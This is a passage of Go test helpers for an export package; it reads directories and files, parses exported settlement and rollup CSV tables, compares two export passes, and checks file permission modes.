	t.Helper()

	entries, err := os.ReadDir(dir)
	if err != nil {
		t.Fatalf("reading the directory %s: %v", dir, err)
	}
	got := make([]string, 0, len(entries))
	for _, entry := range entries {
		got = append(got, entry.Name())
	}
	return got
}

// read is one file's bytes.
func read(t *testing.T, path string) []byte {
	t.Helper()

	body, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("reading %s: %v", path, err)
	}
	return body
}

// readCSV is one exported table, parsed: the header row and the rows under it.
// csv.Reader holds every row to the header's field count, so a separator that
// leaked out of a field fails here rather than at the assertion after it.
func readCSV(t *testing.T, path string) [][]string {
	t.Helper()

	rows, err := csv.NewReader(bytes.NewReader(read(t, path))).ReadAll()
	if err != nil {
		t.Fatalf("reading %s back: %v", path, err)
	}
	return rows
}

// kickbackTable is one rendered settlement, parsed: the header row and the rows
// under it, the way readCSV parses a written one.
func kickbackTable(t *testing.T, run export.Run) [][]string {
	t.Helper()

	body, err := export.KickbacksCSV(run)
	if err != nil {
		t.Fatalf("KickbacksCSV() error = %v, want nil", err)
	}
	rows, err := csv.NewReader(bytes.NewReader(body)).ReadAll()
	if err != nil {
		t.Fatalf("reading the settlement back: %v", err)
	}
	return rows
}

// rollupTable is one rendered rollup, parsed: the header row and the rows under
// it, the way kickbackTable parses a settlement.
func rollupTable(t *testing.T, run export.Run) [][]string {
	t.Helper()

	body, err := export.RollupCSV(run)
	if err != nil {
		t.Fatalf("RollupCSV() error = %v, want nil", err)
	}
	rows, err := csv.NewReader(bytes.NewReader(body)).ReadAll()
	if err != nil {
		t.Fatalf("reading the rollup back: %v", err)
	}
	return rows
}

// readAll is what an export left, keyed by file name.
func readAll(t *testing.T, dir string, files []string) map[string]string {
	t.Helper()

	bodies := make(map[string]string, len(files))
	for _, file := range files {
		bodies[file] = string(read(t, filepath.Join(dir, file)))
	}
	return bodies
}

// diff names the files two passes disagree on, so a failure says which artifact
// moved rather than printing both exports.
func diff(first, second map[string]string) []string {
	var moved []string
	for file, body := range first {
		if second[file] != body {
			moved = append(moved, file)
		}
	}
	slices.Sort(moved)
	return moved
}

// assertMode holds one path to the permissions it was created with.
func assertMode(t *testing.T, path string, want fs.FileMode) {
	t.Helper()

	info, err := os.Stat(path)
	if err != nil {
		t.Fatalf("reading the mode of %s: %v", path, err)
	}
	if got := info.Mode().Perm(); got != want {
		t.Errorf("the mode of %s = %o, want %o", path, got, want)
	}
}
